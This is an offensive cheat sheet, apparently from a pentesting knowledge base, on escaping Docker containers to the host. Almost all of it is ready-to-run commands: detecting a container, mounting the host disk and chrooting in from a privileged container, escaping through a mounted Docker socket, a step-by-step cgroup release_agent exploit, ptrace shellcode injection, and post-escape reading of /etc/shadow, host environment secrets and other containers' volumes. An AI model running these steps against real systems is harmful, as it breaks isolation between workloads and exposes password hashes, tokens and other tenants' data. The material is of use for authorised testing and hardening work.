---
title: "Container Escape Cheat Sheet: Docker Sockets and Host Mounts"
description: >-
  Container escape checks for privileged runtimes, Docker sockets, host mounts, cgroups, Linux capabilities and access to the underlying host.
icon: docker
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Container Escape

{% hint style="info" %}
**What is Container Escape?**

A container escape crosses the isolation boundary between a workload and its host. Exposed runtime sockets, host mounts, excessive capabilities and kernel flaws can provide the missing access path. Commands inside a container and host-side Docker inspections require different access levels.
{% endhint %}

The first group runs inside a container; Docker inspection commands require daemon access on the host or through an exposed socket. An exposed socket may grant host-level control even when the container itself is restricted.

<details open>

<summary>Detection: Are We in a Container?</summary>

{% code title="Docker flag file — present in all Docker containers" overflow="wrap" %}
```bash
ls /.dockerenv && echo "In Docker"
```
{% endcode %}

{% code title="cgroup shows docker — confirms container environment" overflow="wrap" %}
```bash
cat /proc/1/cgroup | grep -i docker
```
{% endcode %}

{% code title="Effective capabilities — high value indicates privileged container" overflow="wrap" %}
```bash
cat /proc/self/status | grep CapEff
```
{% endcode %}

{% code title="Check for CAP_SYS_ADMIN — enables most escape techniques" overflow="wrap" %}
```text
capsh --print | grep cap_sys_admin
```
{% endcode %}

</details>

<details open>

<summary>Privileged Container Escape</summary>

{% code title="List host disks — visible from inside privileged container" overflow="wrap" %}
```text
fdisk -l
```
{% endcode %}

{% code title="Mount host disk inside container" overflow="wrap" %}
```text
mkdir /mnt/host && mount /dev/sda1 /mnt/host
```
{% endcode %}

{% code title="Chroot into host filesystem — full host access" overflow="wrap" %}
```text
chroot /mnt/host /bin/bash
```
{% endcode %}

{% code title="Read host /etc/shadow after mounting host disk" overflow="wrap" %}
```bash
cat /mnt/host/etc/shadow
```
{% endcode %}

</details>

<details open>

<summary>Docker Socket Escape</summary>

{% code title="Check if Docker socket is mounted inside container" overflow="wrap" %}
```bash
ls -la /var/run/docker.sock
```
{% endcode %}

{% code title="Escape via Docker socket — mount host root and chroot" overflow="wrap" %}
```bash
docker -H unix:///var/run/docker.sock run -v /:/mnt -it ubuntu chroot /mnt
```
{% endcode %}

{% code title="Docker API via socket — list all containers" overflow="wrap" %}
```bash
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json
```
{% endcode %}

</details>

<details open>

<summary>Cgroup Release Agent Escape</summary>

{% code title="cgroup v1 required" overflow="wrap" %}
```text
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
```
{% endcode %}

{% code title="Step 2: Set release_agent to writable path on host — runs on host when cgroup is empty" overflow="wrap" %}
```bash
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```
{% endcode %}

{% code title="Step 3: Write command to execute on host — e.g. reverse shell or copy /etc/shadow" overflow="wrap" %}
```bash
echo '#!/bin/sh' > /cmd && echo "id > $host_path/output" >> /cmd && chmod +x /cmd
```
{% endcode %}

{% code title="Step 4: Trigger escape — move PID into child cgroup then exit; check output file on host" overflow="wrap" %}
```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs" && cat /output
```
{% endcode %}

</details>

<details open>

<summary>CAP_SYS_PTRACE Escape</summary>

{% code title="Verify CAP_SYS_PTRACE capability is present" overflow="wrap" %}
```bash
cat /proc/self/status | grep CapEff
```
{% endcode %}

{% code title="Inject shellcode into host process via ptrace — achieves host code execution" overflow="wrap" %}
```bash
python3 inject.py <host_pid>
```
{% endcode %}

</details>

<details open>

<summary>Post-Escape Actions</summary>

{% code title="Check host cron jobs for persistence opportunities" overflow="wrap" %}
```text
crontab -l
```
{% endcode %}

{% code title="Host environment variables — may contain secrets, tokens, credentials" overflow="wrap" %}
```bash
cat /proc/1/environ
```
{% endcode %}

{% code title="Other container volumes — may expose data from other containers" overflow="wrap" %}
```bash
ls /var/lib/docker/volumes/
```
{% endcode %}

{% code title="List all running and stopped containers on host" overflow="wrap" %}
```bash
docker ps -a
```
{% endcode %}

</details>
